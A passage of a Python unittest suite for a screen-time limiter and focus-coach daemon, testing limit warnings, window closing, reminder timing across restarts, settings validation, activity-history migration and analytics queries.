                limit["dailyMinutes"] = 10 + more
                at(second)
            self.assertEqual(note.call_count, 2)
            limit["dailyMinutes"] = 14  # four minutes given back: worth saying when they run out
            self.assertEqual(at(600), 0)
            self.assertEqual(at(790), 0)
            self.assertEqual([c[0][1] for c in note.call_args_list[2:]], ["Games: 4m remaining", "Games: 1m remaining"])
            self.assertEqual(at(841), 1)

    def test_a_closed_window_opened_again_warns_before_it_closes_again(self) -> None:
        for rule_id in ({"id": "g"}, {}):
            for restart in (False, True):
                for kept in (self.daemon.last_notify_at, self.daemon.least_left, self.daemon.last_close_at):
                    kept.clear()
                with self.subTest(rule_id=rule_id, restart=restart), self.limits_at(
                    {**rule_id, "name": "Games", "matchType": "app", "pattern": "^steam$", "dailyMinutes": 10}
                ) as (at, note):
                    self.daemon.close_from.clear()
                    self.daemon.store.conn.execute("DELETE FROM spans")
                    self.show("steam", "Steam")
                    for second in (0, 301, 550):
                        at(second)
                    self.assertEqual(at(601), 1)
                    if restart:
                        self.daemon._keep_timers()
                        self.daemon.coach.extra = json.loads(json.dumps(self.daemon.coach.extra))
                        self.daemon.last_notify_at, self.daemon.least_left = {}, {}
                        self.daemon._restore_timers(self.mod.time.time())
                    told = note.call_count
                    self.daemon.config["limits"][0]["dailyMinutes"] = 11.5  # a minute and a half earned
                    at(602)
                    at(660)
                    self.assertEqual(note.call_count, told + 2, "a warning, and the one at a minute")
                    self.assertEqual(at(691), 2)

    def test_a_reminder_is_not_repeated_every_minute(self) -> None:
        with self.limits_at({"id": "v", "name": "Video", "matchType": "app", "pattern": "^mpv$", "dailyMinutes": 1, "action": "notify"}) as (at, note):
            self.show("mpv", "Film")
            for second in range(0, 1800, 20):
                self.assertEqual(at(second), 0)
            self.assertEqual(note.call_count, 4, "one minute left, reached at one minute, and again at 11 and 21 minutes")

    VIDEO = {"id": "v", "name": "Video", "matchType": "app", "pattern": "^mpv$", "dailyMinutes": 1, "action": "notify"}

    def restarted(self, now: float) -> None:
        """Stop, and start again at this time with nothing but what was stored."""
        self.daemon.coach.save(self.mod.time.time())
        for kept in (self.daemon.last_notify_at, self.daemon.least_left, self.daemon.close_from, self.daemon.limit_left):
            kept.clear()
        self.daemon.coach = Coach(self.daemon.store.conn, self.daemon.config["coach"], now)
        self.daemon._restore_timers(now)

    def test_how_often_a_used_up_limit_reminds_is_a_setting(self) -> None:
        for every, times in ((5, 6), (10, 3), (30, 1), (0, 1)):
            for limit in (self.VIDEO, {**self.VIDEO, "mode": "block"}):
                with self.subTest(every=every, mode=limit.get("mode")):
                    self.daemon.last_notify_at.clear()
                    self.daemon.store.conn.execute("DELETE FROM spans")
                    with self.limits_at(limit, limitRepeatMinutes=every, warningsMinutes=[]) as (at, note):
                        self.show("mpv", "Film")
                        for second in range(60, 60 + 1800, 20):
                            self.assertEqual(at(second), 0)
                        self.assertEqual(note.call_count, times)

    def test_once_a_day_holds_over_restarts_and_ends_at_midnight(self) -> None:
        with self.limits_at({**self.VIDEO, "mode": "block"}, limitRepeatMinutes=0) as (at, note):
            self.show("mpv", "Film")
            at(0)
            self.assertEqual(note.call_count, 1)
            for second in (30, 2000, 9 * 3600, 10 * 3600):  # a quick restart, and long ones
                at(second - 10)
                self.restarted(self.mod.time.time() + 10)
                at(second)
            self.assertEqual(note.call_count, 1)
            midnight = self.mod.local_day_bounds(self.mod.time.time())[1] - self.mod.time.time() + 10 * 3600
            at(midnight + 1)
            at(midnight + 60)
            self.restarted(self.mod.time.time() + 3000)
            at(midnight + 3060)
            self.assertEqual(note.call_count, 2, "the next day it says so once more")

    def test_a_long_pause_keeps_only_that_a_limit_was_used_up(self) -> None:
        now = time.time()
        self.daemon.last_notify_at.update({"v|exceeded": now - 1000, "g|exceeded-closing": now - 1000, "g|warn-300": now - 1000})
        self.daemon.close_from["g"] = (now - 1000, now - 700)
        self.restarted(now + 1000)
        self.assertEqual((list(self.daemon.last_notify_at), self.daemon.close_from), (["v|exceeded"], {}))

    def test_closing_does_not_follow_the_reminder_setting(self) -> None:
        def story(every):
            self.daemon.last_notify_at.clear()
            self.daemon.last_close_at.clear()
            self.daemon.store.conn.execute("DELETE FROM spans")
            with self.limits_at({"id": "g", "name": "Games", "matchType": "app", "pattern": "^zxqv$", "dailyMinutes": 60},
                                limitRepeatMinutes=every) as (at, note):
                self.daemon.close_from.clear()
                self.daemon.limit_left.clear()
                self.show("zxqv", "Zxqv")
                closed = [at(second) for second in range(1, 900, 10)]
                return closed, [c[0][1] for c in note.call_args_list]

        closed, said = story(10)
        self.assertEqual(closed.index(1), 30, "five minutes after it was told")
        self.assertIn("closes in 5 min", said[0])
        for every in (0, 5, 60):
            self.assertEqual(story(every), (closed, said), every)

    def test_changing_the_warning_times_does_not_pile_up_warnings(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "matchType": "app", "pattern": "^steam$", "dailyMinutes": 10}) as (at, note):
            self.daemon.store.conn.execute("DELETE FROM spans")
            self.show("steam", "Steam")
            at(0)

            def choose(second, *times):
                save_config({**self.daemon.config, "warningsMinutes": list(times)}, self.daemon.config_path)
                self.assertEqual(at(second, {"cmd": "reload"}), 0)
                return note.call_count

            told = [choose(120 + i, *times) for i, times in enumerate(([30, 1], [15, 1], [10, 1], [15, 1], [15, 3], [5, 3]))]
            self.assertEqual(told, [1] * 6, "eight minutes left is said once")
            at(301)
            self.assertEqual(note.call_count, 2, "a time that is still to come is not lost")
            choose(302, 5, 1)
            at(541)
            self.assertEqual([c[0][1] for c in note.call_args_list], [f"Games: {n}m remaining" for n in (8, 5, 1)])
            self.assertEqual((at(599), at(601)), (0, 1))

    def test_broken_times_in_the_file_fall_back(self) -> None:
        nan, inf = float("nan"), float("inf")
        for raw, want in (
            (None, [5, 1]), ("5", [5, 1]), (["x"], [5, 1]), ([nan], [5, 1]), ([inf], [5, 1]), ([10**400], [5, 1]), ([True], [5, 1]),
            ([1, "x", 7, 7, 2.5], [7, 2.5, 1]), ([], []), ([0], []), ([-3], []),
        ):
            self.assertEqual(clean_warnings(raw), want, raw)
        for raw in (None, "5", [], True, nan, inf, -inf, -5, 0.5, 1441, 10**400):
            self.assertEqual(clean_limit_repeat(raw), 10, raw)
        self.assertEqual([clean_limit_repeat(n) for n in (0, 1, 7.5, 1440)], [0, 1, 7, 1440])

        with self.limits_at(self.VIDEO) as (at, note):
            self.show("mpv", "Film")
            for bad in ("x", [None], nan, inf, 10**400, {}):
                save_config({**self.daemon.config, "limitRepeatMinutes": bad, "warningsMinutes": bad, "coach": {"driftMinutes": bad, "driftAgainMinutes": bad}},
                            self.daemon.config_path)
                at(100, {"cmd": "reload"})
                self.assertEqual(self.daemon.config["limitRepeatMinutes"], 10)
            self.assertEqual(note.call_count, 1)

    def test_an_old_config_gets_the_default_times(self) -> None:
        cfg = dict(self.daemon.config)
        del cfg["limitRepeatMinutes"]
        cfg["coach"] = {"nudgeMinutes": 45}
        save_config(cfg, self.daemon.config_path)
        self.daemon._handle_command({"cmd": "reload"})
        self.assertEqual(self.daemon.config["limitRepeatMinutes"], 10)
        coach = self.daemon.coach.settings
        self.assertEqual([coach[k] for k in ("nudgeMinutes", "driftEnabled", "driftMinutes", "driftAgainMinutes")], [45, True, 2, 10])

    def test_a_limit_that_warned_closes_on_time(self) -> None:
        noon = dt.datetime.now().replace(hour=12, minute=0, second=0, microsecond=0).timestamp()
        self.daemon.config["limits"] = [
            {"id": "g", "name": "Games", "enabled": True, "matchType": "app", "pattern": "^steam$",
             "mode": "timer", "dailyMinutes": 10, "usePlayBank": False, "schedule": None, "action": "close"}
        ]
        with mock.patch.object(self.mod, "_close_window", return_value=True) as close, mock.patch.object(
            self.mod, "_send_notification"
        ), mock.patch.object(self.mod, "_play_sound"):
            self.show("steam", "Steam")
            self.daemon.span_start_ts = noon
            for second in (0, 300, 540, 599):
                self.daemon._evaluate_limits(noon + second)
            close.assert_not_called()
            self.daemon._evaluate_limits(noon + 600)
            close.assert_called_once()

    def test_a_warning_that_could_only_remind_does_not_count(self) -> None:
        noon = dt.datetime.now().replace(hour=12, minute=0, second=0, microsecond=0).timestamp()
        self.daemon.config["limits"] = [
            {"id": "g", "name": "Games", "enabled": True, "matchType": "app", "pattern": "^steam$",
             "mode": "timer", "dailyMinutes": 10, "usePlayBank": False, "schedule": None, "action": "close"}
        ]
        with mock.patch.object(self.mod, "_close_window", return_value=True) as close, mock.patch.object(
            self.mod, "_send_notification"
        ), mock.patch.object(self.mod, "_play_sound"):
            self.show("steam", "Steam")
            self.daemon.span_start_ts = noon
            self.daemon.config["enforcementMode"] = "remind"
            for second in (0, 300, 660):
                self.daemon._evaluate_limits(noon + second)
            self.daemon.config["enforcementMode"] = "enforce"
            self.daemon._evaluate_limits(noon + 700)
            close.assert_not_called()
            self.daemon._evaluate_limits(noon + 1000)
            close.assert_called_once()

    def test_time_is_not_joined_across_an_update(self) -> None:
        store, base = self.daemon.store, time.time() - 1000
        store.record_span(base, base + 100, "a", "t", "Uncategorized", "neutral", False)
        store.note_update(base + 101)
        store.record_span(base + 101.5, base + 200, "a", "t", "Uncategorized", "neutral", False)
        store.record_span(base + 200, base + 300, "a", "t", "Uncategorized", "neutral", False)
        self.assertEqual([round(r[0] - base, 1) for r in store.conn.execute("SELECT end_ts FROM spans ORDER BY id")], [100, 300])

    def test_an_app_is_looked_up_once_its_address_is_known(self) -> None:
        self.daemon.config["minDwellSeconds"] = 0
        with mock.patch.object(self.mod, "is_game_process", side_effect=lambda _a, pid: pid == 7), mock.patch.object(
            self.mod, "_query_pid", side_effect=lambda a: 7 if a == "b7" else None
        ):
            self.daemon._handle_hypr_line("activewindow>>zxqv.exe,Zxqv", now_ts=time.time())
            self.daemon._handle_hypr_line("activewindowv2>>b7", now_ts=time.time())
        self.assertEqual(self.daemon.active_activity, "playing")

    def test_updating_history_leaves_todays_groups_alone(self) -> None:
        now, store = time.time(), self.daemon.store
        today = self.mod.local_day_bounds(now)[0]
        for start in (today - 500, today + 1):
            store.record_span(start, start + 60, "Zxqv.x86_64", "Zxqv", "Uncategorized", "neutral", False)
        store.conn.execute("PRAGMA user_version = 4")
        self.daemon._update_history()
        self.assertEqual([r[0] for r in store.conn.execute("SELECT group_name FROM spans ORDER BY start_ts")], ["play", "neutral"])

    def test_plain_group_labels_stay_open_until_an_activity_is_chosen(self) -> None:
        self.show("brave-browser", "Zorblax 1 - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "focus"})
        active = self.sent[-1]["active"]
        self.assertEqual((active["chosen"], active["activityUnsure"]), (True, True))
        self.daemon._handle_command({"cmd": "override", "group": "working"})
        active = self.sent[-1]["active"]
        self.assertEqual((active["activity"], active["activityUnsure"]), ("working", False))

    def test_relabel_never_mixes_groups(self) -> None:
        store = self.daemon.store
        store.record_span(100, 200, "brave-browser", "Clip", "Chill > Video", "play", False, None, "watching")
        for group in ("work", "neutral"):
            store.relabel_events("brave-browser", "Clip", group, None, "watching")
            row = store.conn.execute("SELECT group_name, activity FROM spans").fetchone()
            self.assertEqual(tuple(row), (group, None))

    def test_old_history_gets_activities(self) -> None:
        store = self.daemon.store
        store.record_span(100, 200, "brave-browser", "Hash Tables Lecture", "Focus > AI Learned", "work", False, "work")
        store.record_span(300, 400, "steam", "Steam", "Chill > Gaming", "play", False)
        store.fill_activities(self.daemon.classifier, self.daemon.ml_model, self.daemon.config["ml"])
        got = [tuple(r) for r in store.conn.execute("SELECT activity, override_group FROM spans ORDER BY start_ts")]
        self.assertEqual(got, [("studying", "work"), ("playing", None)])

    def test_history_from_the_four_activities_moves_once(self) -> None:
        store, model = self.daemon.store, self.daemon.ml_model
        old = [  # app, title, group, override, old activity, expected
            ("brave-browser", "fix: merge pull request - GitHub", "work", "work", "working", "coding"),
            ("brave-browser", "Zorblax", "work", "work", "working", "working"),
            ("brave-browser", "Hash Tables Lecture", "work", None, "studying", "studying"),
            ("steam", "Steam", "play", None, "playing", "playing"),
            ("brave-browser", "Galatasaray maç özeti", "play", "play", "chilling", "watching"),
            ("brave-browser", "Quuxly", "play", "play", "chilling", None),
            ("quran-reader", "Quran Reader", "neutral", "neutral", None, "worship"),
            ("brave-browser", "Blorp", "neutral", "neutral", None, None),
        ]
        for i, (app, title, group, override, activity, _want) in enumerate(old):
            store.conn.execute(
                "INSERT INTO spans (start_ts, end_ts, app, title, category, group_name, is_afk, override_group, activity)"
                " VALUES (?, ?, ?, ?, 'Focus > Study Session', ?, 0, ?, ?)",
                (100 * i, 100 * i + 60, app, title, group, override, activity),
            )
        for title, label, activity in (("Galatasaray maç özeti", "play", "chilling"), ("Zorblax", "work", "working")):
            store.conn.execute(
                "INSERT INTO ml_examples (ts, app, title, label, activity) VALUES (1, 'brave-browser', ?, ?, ?)",
                (title, label, activity),
            )
        store.conn.execute("PRAGMA user_version = 4")
        store.conn.commit()

        # Another process may read before the daemon has moved anything.
        with ActivityStore(store.db_path) as other:
            totals = other.query_summary(0, 1000)
            self.assertEqual(sum(totals["activities"][a] for a in ("playing", "watching", "browsing")), totals["playSec"])
            self.assertEqual(PersonalClassifier(other.conn).activity("brave-browser", "Galatasaray maç özeti", "play"),
                             ("watching", 1.0))

        rows = lambda: [tuple(r) for r in store.conn.execute(  # noqa: E731
            "SELECT title, group_name, start_ts, end_ts, activity FROM spans ORDER BY start_ts")]
        before = rows()
        self.daemon._update_history()
        after = rows()
        self.assertEqual([r[:4] for r in after], [r[:4] for r in before], "no time or group is lost")
        for (_a, title, *_rest, want), row in zip(old, after):
            if title == "Quuxly":
                self.assertIn(row[4], ("watching", "browsing"))
            else:
                self.assertEqual(row[4], want, title)
        labels = lambda: store.conn.execute("SELECT activity FROM ml_examples ORDER BY id").fetchall()  # noqa: E731
        self.assertEqual([r[0] for r in labels()], ["watching", "working"])

        store.conn.execute("PRAGMA user_version = 4")
        self.daemon._update_history()
        self.assertEqual(rows(), after, "a second run changes nothing")

        # An older FocusGuard that is still open can write an old name later.
        store.conn.execute("UPDATE spans SET activity = 'chilling' WHERE title = 'Steam'")
        self.daemon._update_history()
        self.assertFalse(store.has_legacy_activities())
        self.assertEqual(model.stats()["activityCounts"]["watching"], 1)

    def test_a_label_leaves_time_from_before_an_update_alone(self) -> None:
        store, now = self.daemon.store, time.time()
        day_start = dt.datetime.fromtimestamp(now).replace(hour=0, minute=0, second=0, microsecond=0).timestamp()
        self.assertEqual(store.rescore_from(now), day_start)
        store.note_update(day_start + 60)
        self.assertEqual(store.rescore_from(day_start + 120), day_start + 60)

        span = lambda start, end: store.conn.execute(  # noqa: E731
            "INSERT INTO spans (start_ts, end_ts, app, title, category, group_name, is_afk) "
            "VALUES (?, ?, 'steam', 'Steam', 'Uncategorized', 'neutral', 0)", (start, end))
        span(day_start + 10, day_start + 50)
        span(day_start + 70, day_start + 80)
        self.daemon._rescore_today(day_start + 120)
        self.assertEqual([r[0] for r in store.conn.execute("SELECT group_name FROM spans ORDER BY start_ts")], ["neutral", "play"])

    def test_app_limit_still_closes_a_page_the_model_decided(self) -> None:
        self.daemon.config["limits"] = [
            {"id": "x", "name": "Brave", "enabled": True, "matchType": "app", "pattern": "^brave-browser$",
             "mode": "block", "dailyMinutes": 0, "usePlayBank": False, "schedule": None, "action": "close"}
        ]
        with mock.patch.object(self.mod, "_close_window", return_value=True) as close, mock.patch.object(
            self.mod, "_send_notification"
        ):
            self.show("brave-browser", "Galatasaray maç özeti goller - Brave")
            self.daemon._evaluate_limits()
            close.assert_called_once()

    def test_session_command_gives_the_benefit_of_the_doubt(self) -> None:
        with mock.patch.object(self.mod, "_send_reminder") as remind:
            self.show("brave-browser", "Zxqv Blorp - YouTube - Brave")
            self.assertEqual(self.daemon.active_group, "play")
            self.daemon._handle_command({"cmd": "session", "action": "start", "focus": 30, "break": 5})
            self.assertEqual((self.daemon.active_group, self.daemon.active_category), ("work", "Focus > Focus Session"))
            coach = self.sent[-1]["coach"]
            self.assertEqual((coach["phase"], coach["totalSec"], coach["focusMinutes"]), ("focus", 1800, 30))
            saved = json.loads(self.daemon.config_path.read_text(encoding="utf-8"))
            self.assertEqual((saved["coach"]["focusMinutes"], saved["coach"]["breakMinutes"]), (30, 5))
            now = time.time()
            self.assertTrue(self.daemon._coach_tick(now + 1801))
            remind.assert_called_once_with("break", 5, self.daemon.coach.session_id)
            self.assertEqual(self.daemon.active_group, "play")
            self.daemon._handle_command({"cmd": "session", "action": "stop"})
            self.assertEqual(self.sent[-1]["coach"]["phase"], "idle")

    def test_the_icon_travels_with_the_status(self) -> None:
        for value, icon in (("badge", "badge"), ("peak", "peak"), (["badge"], "peak")):
            self.mod.save_config({**self.daemon.config, "barIcon": value}, self.daemon.config_path)
            self.daemon._handle_command({"cmd": "reload"})
            self.assertEqual(self.sent[-1]["barIcon"], icon)
        self.daemon._handle_command({"cmd": "set_enforcement", "mode": "remind"})
        self.assertEqual(json.loads(self.daemon.config_path.read_text(encoding="utf-8"))["barIcon"], ["badge"], "what the user wrote stays")

    def test_every_card_has_the_same_sign(self) -> None:
        with mock.patch.object(self.mod.shutil, "which", side_effect=lambda name: "/bin/" + name), mock.patch.object(self.mod.subprocess, "Popen") as popen:
            self.mod._send_reminder("nudge", 10)
            self.mod._send_notification("-t", "body", urgency="critical")
        for call in popen.call_args_list:
            self.assertEqual(call[0][0][:3], ["/bin/omarchy-notification-send", "-g", self.mod.CARD_GLYPH])
        self.assertEqual(len(popen.call_args_list), 2)

    def test_reminders_have_text_and_known_actions(self) -> None:
        for kind in ("nudge", "stand", "drift", "break", "resume"):
            with mock.patch.object(self.mod.shutil, "which", return_value="/bin/true"), mock.patch.object(
                self.mod.subprocess, "Popen"
            ) as popen:
                self.mod._send_reminder(kind, 10, 7)
            words = popen.call_args[0][0]
            self.assertNotIn("{m}", " ".join(words))
            for i, word in enumerate(words):
                if word == "session":
                    self.assertIn(words[i + 1], ("start", "stop:7", "skip:7", "extend:7", "dismiss", "seen"))
            if "--action" in words:
                self.assertEqual(words[words.index("--action") + 5], "seen")

    def test_model_alone_never_closes_a_window(self) -> None:
        self.daemon.config["enforcementMode"] = "enforce"
        self.daemon.config["limits"] = [
            {"id": "x", "name": "Leisure", "enabled": True, "matchType": "category", "pattern": "^Chill",
             "mode": "block", "dailyMinutes": 0, "usePlayBank": False, "schedule": None, "action": "close"}
        ]
        with mock.patch.object(self.mod, "_close_window", return_value=True) as close, mock.patch.object(
            self.mod, "_send_notification"
        ):
            self.show("brave-browser", "Galatasaray maç özeti goller - Brave")
            self.assertEqual(self.daemon.active_category, "Chill > AI Learned")
            self.daemon._evaluate_limits()
            close.assert_not_called()
            self.daemon.config["limits"][0].update(matchType="group", pattern="leisure")
            self.daemon._evaluate_limits()
            close.assert_not_called()
            self.show("steam", "Steam")
            self.daemon._evaluate_limits()
            close.assert_called_once()


class TestCoach(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.store = ActivityStore(Path(self.tmp.name) / "a.db")
        self.now = dt.datetime.now().replace(hour=12, minute=0, second=0, microsecond=0).timestamp()
        self.coach = Coach(self.store.conn, {"focusMinutes": 25, "breakMinutes": 5}, self.now)
        self.coach.observe(self.now, "neutral", False)

    def tearDown(self) -> None:
        self.store.close()
        self.tmp.cleanup()

    def spend(self, minutes: float, group: str = "work", afk: bool = False) -> list:
        """Do one thing for a while, waking only when the coach asks to be woken."""
        self.coach.observe(self.now, group, afk)
        end, kinds, wakes = self.now + minutes * 60, [], 0
        while self.now < end:
            wait = self.coach.next_wakeup(self.now)
            self.now = min(end, self.now + (wait if wait is not None else 1e9))
            kinds += [r["kind"] for r in self.coach.observe(self.now, group, afk)]
            wakes += 1
            self.assertLess(wakes, 60, "waking too often")
        return kinds

    def outcomes(self) -> list:
        return [tuple(r) for r in self.store.conn.execute("SELECT kind, outcome FROM coach_prompts ORDER BY id")]

    def test_session_counts_only_focus_then_break_then_resume(self) -> None:
        self.coach.start(self.now)
        self.assertEqual(self.spend(20), [])
        self.assertEqual(self.spend(10, "play"), ["drift"])
        self.assertEqual(self.coach.status(self.now)["paused"], "leisure")
        self.assertEqual(self.spend(30, afk=True), [])
        self.assertEqual(round(self.coach.done_sec), 20 * 60)
        self.assertEqual(self.spend(5, "neutral"), ["break"])
        self.assertEqual(self.coach.phase, "break")
        self.assertEqual(self.spend(5, afk=True), ["resume"])
        self.assertEqual(self.coach.phase, "idle")
        self.spend(3)
        self.assertEqual(self.outcomes(), [("drift", "ignored"), ("break", "followed"), ("resume", "followed")])
        got = self.store.query_coach(7, self.now)
        self.assertEqual(
            got["sessions"],
            {"started": 1, "finished": 1, "focusSec": 1500, "driftSec": 600, "breaksTaken": 1, "breaksDue": 1},
        )
        self.assertEqual((got["daily"][-1]["followed"], got["daily"][-1]["ignored"], len(got["daily"])), (2, 1, 7))

    def test_working_through_the_break_or_putting_it_off_is_ignoring_it(self) -> None:
        self.coach.start(self.now)
        self.assertEqual(self.spend(25), ["break"])
        self.coach.extend(self.now)
        self.assertEqual(self.spend(5), ["break"])
        self.assertEqual(self.spend(5), ["resume"])
        self.assertEqual(self.outcomes()[:2], [("break", "ignored"), ("break", "ignored")])
        self.assertEqual(self.store.query_coach(1, self.now)["sessions"]["breaksTaken"], 0)

    def test_nudge_after_half_an_hour_without_focus(self) -> None:
        self.coach.settings["standEnabled"] = False
        self.assertEqual(self.spend(29, "play"), [])
        self.assertEqual(self.spend(2, "play"), ["nudge"])
        self.assertEqual(self.spend(12, "play"), [])
        self.assertEqual(self.spend(3), [])
        self.assertEqual(self.spend(29, "neutral"), [])
        self.assertIn("nudge", self.spend(2, "neutral"))
        self.coach.start(self.now)
        self.assertEqual([o for k, o in self.outcomes() if k == "nudge"], ["ignored", "followed"])

    def test_nudge_forgets_after_a_long_time_away_and_can_be_off(self) -> None:
        self.spend(25, "play")
        self.spend(15, "play", afk=True)
        self.assertEqual(self.spend(25, "play"), [])
        self.coach.settings = clean_settings({"nudgeEnabled": False, "standEnabled": False})
        self.assertEqual(self.spend(300, "play"), [])
        self.assertIsNone(self.coach.next_wakeup(self.now))

    def test_stand_up_after_an_hour(self) -> None:
        self.assertEqual(self.spend(61), ["stand"])
        self.spend(4, afk=True)
        self.assertEqual(self.spend(59), [])
        self.assertEqual(self.spend(2), ["stand"])
        self.spend(11)
        self.assertEqual(self.outcomes(), [("stand", "followed"), ("stand", "ignored")])

    def test_restart_loses_nothing(self) -> None:
        self.coach.start(self.now)
        self.spend(10)
        self.coach.save(self.now)
        self.coach = Coach(self.store.conn, self.coach.settings, self.now + 20)
        self.now += 20
        self.coach.observe(self.now, "work", False, 5.0)
        self.assertEqual((self.coach.phase, round(self.coach.done_sec)), ("focus", 620))
        self.assertEqual(self.spend(14), [])
        self.assertEqual(self.spend(1), ["break"])

        self.coach = Coach(self.store.conn, self.coach.settings, self.now + 5)
        self.now += 5
        self.assertEqual((self.coach.phase, [p["kind"] for p in self.coach.pending]), ("break", ["break"]))
        self.assertEqual(self.spend(5, afk=True), ["resume"])
        self.assertIn(("break", "followed"), self.outcomes())

    def test_reminder_counters_survive_a_restart(self) -> None:
        self.spend(29, "play")
        self.coach.save(self.now)
        self.coach = Coach(self.store.conn, self.coach.settings, self.now + 10)
        self.assertEqual(self.spend(2, "play"), ["nudge"])
        self.spend(5, "play")
        self.coach = Coach(self.store.conn, self.coach.settings, self.now)
        self.spend(6, "play")
        self.assertEqual(self.outcomes(), [("nudge", "ignored")])

    def test_ten_minutes_gone_is_a_pause(self) -> None:
        self.spend(58)
        self.now += 600
        self.coach = Coach(self.store.conn, self.coach.settings, self.now)
        self.assertEqual(self.spend(30), [])

    def test_long_gap_starts_afresh_and_a_medium_one_is_not_counted(self) -> None:
        self.coach.start(self.now)
        self.spend(10)
        later = Coach(self.store.conn, None, self.now + 600)
        later.observe(self.now + 600, "work", False)
        self.assertLessEqual(round(later.done_sec), 600)
        self.assertEqual(Coach(self.store.conn, None, self.now + 3600).phase, "idle")

    def test_sleep_is_time_away(self) -> None:
        self.coach.settings["nudgeEnabled"] = False
        mono = 0.0
        self.coach.observe(self.now, "work", False, mono)
        for minutes, awake in ((50, True), (60, False), (55, True)):
            self.now += minutes * 60
            mono += minutes * 60 if awake else 0
            self.assertEqual(self.coach.observe(self.now, "work", False, mono), [])
        self.now, mono = self.now + 360, mono + 360
        self.assertEqual([r["kind"] for r in self.coach.observe(self.now, "work", False, mono)], ["stand"])

    def test_drift_reminders_do_not_pile_up(self) -> None:
        self.coach.settings["focusMinutes"] = 240
        self.coach.start(self.now)
        kinds: list = []
        for _ in range(10):
            kinds += self.spend(130 / 60, "play")
            kinds += self.spend(5 / 60)
        self.assertLessEqual(kinds.count("drift"), 2)

    def test_drift_times_are_settings_and_apply_at_once(self) -> None:
        self.coach.settings = clean_settings({"focusMinutes": 240, "driftMinutes": 5, "driftAgainMinutes": 30})
        self.coach.start(self.now)
        self.assertEqual(self.spend(4.9, "play"), [])
        self.assertEqual(self.spend(0.2, "play"), ["drift"])
        self.assertEqual(self.spend(30, "play"), [], "once for each drift")
        self.spend(2)
        self.assertEqual(self.spend(6, "play"), ["drift"])
        self.spend(2)
        self.assertEqual(self.spend(21, "play"), [], "too soon after the last one")
        self.coach.settings["driftAgainMinutes"] = 5
        self.assertEqual(self.spend(0.1, "play"), ["drift"])

    def test_no_drift_reminder_when_it_is_off(self) -> None:
        self.coach.settings = clean_settings({"focusMinutes": 25, "driftEnabled": False})
        self.coach.start(self.now)
        self.coach.observe(self.now, "play", False)
        self.assertIsNone(self.coach.next_wakeup(self.now))
        self.assertEqual(self.spend(20, "play"), [])
        self.assertEqual(self.store.query_coach(1, self.now)["sessions"]["driftSec"], 1200)
        self.coach.away_since(self.now, self.now - 300)
        self.assertEqual(round(self.coach.drift_sec), 900, "nobody was there")
        self.assertEqual(self.spend(25), ["break"])

    def test_the_wait_for_the_next_drift_reminder_outlives_a_long_pause(self) -> None:
        self.coach.settings = clean_settings({"driftAgainMinutes": 60})
        self.coach.start(self.now)
        self.assertEqual(self.spend(3, "play"), ["drift"])
        self.coach.stop(self.now)
        self.now += 1800
        self.coach = Coach(self.store.conn, self.coach.settings, self.now)
        self.coach.start(self.now)
        self.assertEqual(self.spend(20, "play"), [])
        self.assertEqual(self.spend(10, "play"), ["drift"])

    def test_not_now_and_stop_keep_the_sitting_time(self) -> None:
        self.assertEqual(self.spend(31, "neutral"), ["nudge"])
        self.coach.dismiss(self.now)
        self.assertIn("stand", self.spend(36, "neutral"))
        self.spend(40)
        self.coach.start(self.now)
        self.spend(10)
        self.coach.stop(self.now)
        self.assertEqual(self.spend(12), ["stand"])

    def test_old_buttons_do_not_touch_a_new_session(self) -> None:
        self.coach.start(self.now)
        self.spend(25)
        old = self.coach.session_id
        self.coach.start(self.now)
        self.coach.stop(self.now, old)
        self.coach.skip(self.now)
        self.assertEqual(self.coach.phase, "focus")

    def test_reminders_wait_until_they_can_be_seen(self) -> None:
        unseen = {"now": True}
        self.coach._cannot_show = lambda: unseen["now"]
        self.assertEqual(self.spend(45, "play"), [])
        unseen["now"] = False
        self.assertEqual(self.spend(2, "play"), ["nudge"])
        unseen["now"] = True
        self.coach.start(self.now)
        self.assertEqual(self.spend(25), ["break"])
        unseen["now"] = False
        self.assertEqual(self.spend(2, afk=True), ["break"])
        self.coach.stop(self.now)
        unseen["now"] = True
        self.coach.start(self.now)
        self.spend(25)
        self.coach.stop(self.now)
        self.assertEqual(self.outcomes()[-1], ("break", None))

    def test_settings_are_corrected(self) -> None:
        got = clean_settings({"focusMinutes": 9999, "breakMinutes": "x", "nudgeEnabled": "yes", "standMinutes": True})
        self.assertEqual((got["focusMinutes"], got["breakMinutes"], got["nudgeEnabled"], got["standMinutes"]), (240, 10, True, 60))
        self.assertEqual(clean_settings(None)["nudgeMinutes"], 30)
        for bad in ("x", None, True, [], float("nan"), float("inf")):
            got = clean_settings({"driftEnabled": "no", "driftMinutes": bad, "driftAgainMinutes": bad})
            self.assertEqual((got["driftEnabled"], got["driftMinutes"], got["driftAgainMinutes"]), (True, 2, 10), bad)
        got = clean_settings({"driftMinutes": 0, "driftAgainMinutes": 10**400})
        self.assertEqual((got["driftMinutes"], got["driftAgainMinutes"]), (1, 60))


class TestAnalyticsAndRelabel(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.db_path = Path(self.tmp.name) / "activity.db"
        self.store = ActivityStore(self.db_path)
        self.model = PersonalClassifier(self.store.conn, min_examples=6)

    def tearDown(self) -> None:
        self.store.close()
        self.tmp.cleanup()

    def test_timeline_daily_series_insights_and_relabel(self) -> None:
        day2_morning = dt.datetime(2026, 5, 11, 9, 0, 0).timestamp()
        day1_morning = dt.datetime(2026, 5, 10, 10, 0, 0).timestamp()

        # Day 1: 30m coding
        self.store.record_span(day1_morning, day1_morning + 1800, "code", "app.py", "Focus > Coding", "work", False)

        # Day 2: 20m coding -> distracted by YouTube (10m) -> 15m coding (active streak)
        self.store.record_span(day2_morning, day2_morning + 1200, "code", "main.py", "Focus > Coding", "work", False)
        self.store.record_span(
            day2_morning + 1200,
            day2_morning + 1800,
            "brave-browser",
            "Random Vlog - YouTube",
            "Chill > Video",
            "play",
            False,
        )
        self.store.record_span(day2_morning + 1800, day2_morning + 2700, "code", "main.py", "Focus > Coding", "work", False)
        now_ts = day2_morning + 2710

        # query_timeline
        timeline = self.store.query_timeline(day2_morning, now_ts)
        self.assertEqual(len(timeline), 3)
        self.assertEqual(timeline[0]["app"], "code")
        self.assertEqual(timeline[1]["group"], "play")
        self.assertAlmostEqual(timeline[1]["duration"], 600.0)

        # query_daily_series
        series = self.store.query_daily_series(days=2, now_ts=now_ts)
        self.assertEqual(len(series), 2)
        self.assertEqual(series[0]["date"], "2026-05-10")
